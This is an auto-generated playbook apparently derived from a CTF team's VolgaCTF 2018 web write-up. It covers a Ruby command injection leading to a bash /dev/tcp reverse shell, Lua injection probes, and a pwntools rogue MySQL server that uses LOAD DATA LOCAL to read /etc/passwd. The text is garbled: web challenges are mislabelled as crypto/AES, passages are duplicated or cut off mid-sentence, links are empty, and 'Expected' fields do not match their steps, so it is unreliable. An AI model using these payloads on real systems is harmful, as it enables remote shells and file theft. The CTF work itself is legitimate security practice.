# Volgactf CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5ABBE8ADBA4A9DBC`
> Repository: balsn/ctf_writeup
> Original path: 20180324-volgactf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180324-volgactf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** 20180324 Volgactf
**Difficulty:** 

## Description

By manipulting the parameter page?id[]=18 to triger a error, we can see part of the source code. We soon found a hidden page at page?id=18 In the page we can POST a url, and the server will fetch it. The server agent is ruby. Take a look at [CVE-2017-17405](), ruby's feature. So let's get a reverse shell. cat /flag and win!

## Concept

By manipulting the parameter page?id[]=18 to triger a error, we can see part of the source code. We soon found a hidden page at page?id=18 In the page we can POST a url, and the server will fetch it. The server agent is ruby. Take a look at [CVE-2017-17405](), ruby's feature. So let's get a reverse shell. cat /flag and win!

## Objective

Reproduce the documented solution for Volgactf CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Old Government Site (solved by sasdf, written by bookgin)
- Guess book (solved by shw15 and sasdf, written by bookgin)
- Corp monitoring (unsolved, written by bookgin, special thanks to admin Aleksey)
- Corp monitoring (unsolved, written by bookgin, special thanks to admin Aleksey) (command 2)

## Tools

curl, netcat, python, pwntools, file

## Phases

### exploitation: Old Government Site (solved by sasdf, written by bookgin)

By manipulting the parameter page?id[]=18 to triger a error, we can see part of the source code. We soon found a hidden page at page?id=18 In the page we can POST a url, and the server will fetch it. The server agent is ruby. Take a look at [CVE-2017-17405](), ruby's feature. So let's get a reverse shell. cat /flag and win!

Documented artifact:
# POST the url
|bash -c 'bash -i >& /dev/tcp/{target_ip}/5678 0>&1'

### exploitation: Guess book (solved by shw15 and sasdf, written by bookgin)

People can create a post with title and content in the website, but no sign of XSS. We find lots of fake flags , as well as a shared Google doc link where people can make some fun there. Soon after, sasdf found the serach query is vulnerable to injection. Here is the PoC: But this is not MySQL, becasue MySQL is case insentitive. After a few tries, we still have no idea what kind of this SQL language is, and stuck for hours. Here comes the CTF saver. shw15 found it is Lua. The syntax is simply os

```bash
# bbb
GET '/search?search=" and "bbb HTTP/1.0\r\n\r\n'
# 2
GET '/search?search=" and 1+1 or " HTTP/1.0\r\n\r\n
# error
GET '/search?search=" AND 1+1 or " HTTP/1.0\r\n\r\n
```

### exploitation: Corp monitoring (unsolved, written by bookgin, special thanks to admin Aleksey)

A monitoring server will monitor the host via this API The timestamp doesn't matter at all. http://corpmonitoring.quals.2018.volgactf.ru:5000/api/check_host?target=corpmonitoring.quals.2018.volgactf.ru&_=1521894046582 We tried some SQL/command injection but failed. By scanning the host, we found listening ports 21(ftp),22(ssh),80(http),3306(mysql),5000(monitoring website). Also, we tried to make the host monitor our server, /api/check_host?target=MYIP. The monitoring procedure is: TCP handshake

```python
#!/usr/bin/env python3
# Python 3.6.4
from pwn import *

server = listen(3306)

server.wait_for_connection()
# Server Greeting
server.send(bytes.fromhex('4a0000000a352e372e32310007000000447601417b4f123700fff7080200ff8115000000000000000000005c121c5e6f7d387a4515755b006d7973716c5f6e61746976655f70617373776f726400'))
# Client login request
print(server.recv())
# Server Response OK
server.send(bytes.fromhex('0700000200000002000000'))
# Client SQL query
print(server.recv())
# Server response with evil
query_ok = bytes.fromhex('0700000200000002000000')
dump_etc_passwd = bytes.fromhex('0c000001fb2f6574632f706173737764')
server.send(dump_etc_passwd)

# This contains the flag <REDACTED_FLAG>
print(server.recv())
```

**Expected:** SHOW DATABASES The first idea is to perform a man-in-the-middle attack, making the monitoring host connect to itself and intercepting the query.

### exploitation: Corp monitoring (unsolved, written by bookgin, special thanks to admin Aleksey) (command 2)

A monitoring server will monitor the host via this API The timestamp doesn't matter at all. http://corpmonitoring.quals.2018.volgactf.ru:5000/api/check_host?target=corpmonitoring.quals.2018.volgactf.ru&_=1521894046582 We tried some SQL/command injection but failed. By scanning the host, we found listening ports 21(ftp),22(ssh),80(http),3306(mysql),5000(monitoring website). Also, we tried to make the host monitor our server, /api/check_host?target=MYIP. The monitoring procedure is: TCP handshake

Documented artifact:
.... .... 1... .... = Can Use LOAD DATA LOCAL: Set

**Expected:** SHOW DATABASES The first idea is to perform a man-in-the-middle attack, making the monitoring host connect to itself and intercepting the query.

### exploitation: Lazy Admin (solved by sasdf & bookgin, written by bookgin)

First, navigate to robots.txt and found unauthorized_users.txt is disallowed. The file contains username and password. Next, we are allowed to send a URL link to admin. However, the hostname will be overwritten. Thus it's unable to redirect the admin to other websites. We also note that the header Access-Control-Allow-Credentials is set, which is obvious a challenge about XSS attack. Then here is the key: If you're not logged in, access profile.php will redirect to index.php?redir=profile.php. I

Documented artifact:
Acctually it works. We just decode it and get the flag. It seems that the bot is using phantomjs with `-web-security=false`, which disables cross domain XHR.

I spent lots of time on trying to bypass same origin policy, but I don't know they disable the feature. Next time I'll remember just give it a try first!

### SEO kings (solved by sasdf & bookgin, written by bookgin)

In the challenge, there is only one page with a form. We first manipulate some parameters to see if injection is possible. We accidently found a error page with lots of useful information by trying sending an array `site[]=`.

**Expected:** So we have part of the ruby source code:

### exploitation: Lazy Admin (solved by sasdf & bookgin, written by bookgin) (command 2)

First, navigate to robots.txt and found unauthorized_users.txt is disallowed. The file contains username and password. Next, we are allowed to send a URL link to admin. However, the hostname will be overwritten. Thus it's unable to redirect the admin to other websites. We also note that the header Access-Control-Allow-Credentials is set, which is obvious a challenge about XSS attack. Then here is the key: If you're not logged in, access profile.php will redirect to index.php?redir=profile.php. I

Documented artifact:
Phantomjs? Cool, it's XSS challenge. However, we tried various of XSS payload but they all failed to work. ([NULLKrypt3rs](https://github.com/NULLKrypt3rs/CTFs/blob/master/VolgaCTF-2018/SEOkings.md) makes the XSS work, actually.) Therefore, we start to try other attacks.

The ruby source uses `URI.escape(site)` to prevent command injection. It sounds sorts of weird. Why escape URI? It shoud escape command line parameters. That's the signal of possible command line injection.

Here is the PoC:

**Expected:** So we have part of the ruby source code:

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180324-volgactf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180324-volgactf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
